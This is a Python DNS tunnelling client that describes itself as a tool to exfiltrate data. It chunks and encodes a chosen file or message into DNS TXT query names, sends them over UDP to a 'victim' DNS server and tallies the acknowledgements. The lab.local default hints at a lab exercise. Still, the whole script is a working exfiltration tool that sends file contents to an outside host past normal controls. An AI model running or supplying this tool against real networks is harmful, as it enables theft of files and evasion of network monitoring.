#!/usr/bin/env python3
import argparse
import random
import socket
import string
import sys
import time

from pktlib import build_dns_query, encode_chunk, parse_dns

SID = "".join(random.choices(string.ascii_lowercase + string.digits, k=6))


def split_data(data, chunk_size):
    return [data[i:i + chunk_size] for i in range(0, len(data), chunk_size)]


def run(server, port, chunks, domain, delay, timeout, sid, quiet):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(0.5)
    sock.bind(("0.0.0.0", 0))
    total_queries = 0
    acks = 0
    n = len(chunks)

    def send(qname):
        nonlocal total_queries
        q, _ = build_dns_query(qname, qtype=16)
        sock.sendto(q, (server, port))
        total_queries += 1

    send("start.%s.%d.tun.%s" % (sid, n, domain))
    for i, chunk in enumerate(chunks):
        send("%04d.%s.%s.tun.%s" % (i, encode_chunk(chunk), sid, domain))
        if not quiet:
            sys.stdout.write("\r[*] sent chunk %d/%d (%d bytes)   " % (i + 1, n, len(chunk)))
            sys.stdout.flush()
        time.sleep(delay)
    send("end.%s.tun.%s" % (sid, domain))
    if not quiet:
        sys.stdout.write("\n")

    deadline = time.time() + max(3.0, timeout * 2)
    while time.time() < deadline:
        try:
            data, _ = sock.recvfrom(4096)
        except socket.timeout:
            continue
        resp = parse_dns(data)
        if not resp:
            continue
        for ans in resp["answers"]:
            for t in ans["txt"]:
                acks += 1
                if not quiet:
                    print("    <- %s" % t)
    return total_queries, acks


def main():
    ap = argparse.ArgumentParser(description="DNS tunnel client: exfiltrates data as TXT queries to the victim DNS server")
    ap.add_argument("--server", required=True, help="victim DNS server IP")
    ap.add_argument("--port", type=int, default=53)
    ap.add_argument("--file", help="file to exfiltrate")
    ap.add_argument("--message", help="inline message to exfiltrate")
    ap.add_argument("--domain", default="lab.local")
    ap.add_argument("--chunk", type=int, default=32, help="bytes per DNS query (max ~32)")
    ap.add_argument("--delay", type=float, default=0.02, help="seconds between queries")
    ap.add_argument("--timeout", type=float, default=2.0)
    ap.add_argument("--quiet", action="store_true")
    args = ap.parse_args()

    if args.file:
        with open(args.file, "rb") as f:
            data = f.read()
        source = args.file
    elif args.message:
        data = args.message.encode()
        source = "inline message"
    else:
        ap.error("provide --file or --message")

    chunks = split_data(data, args.chunk)
    print("[*] session=%s payload=%s bytes=%d chunks=%d -> %s:%d" % (SID, source, len(data), len(chunks), args.server, args.port))
    queries, acks = run(args.server, args.port, chunks, args.domain, args.delay, args.timeout, SID, args.quiet)
    print("[*] sent %d DNS queries, received %d acks" % (queries, acks))
    if acks >= queries:
        print("[+] tunnel complete: data handed off to %s" % args.server)
    else:
        print("[-] some acks missing (check dns_server.py on victim + firewall)")


if __name__ == "__main__":
    main()
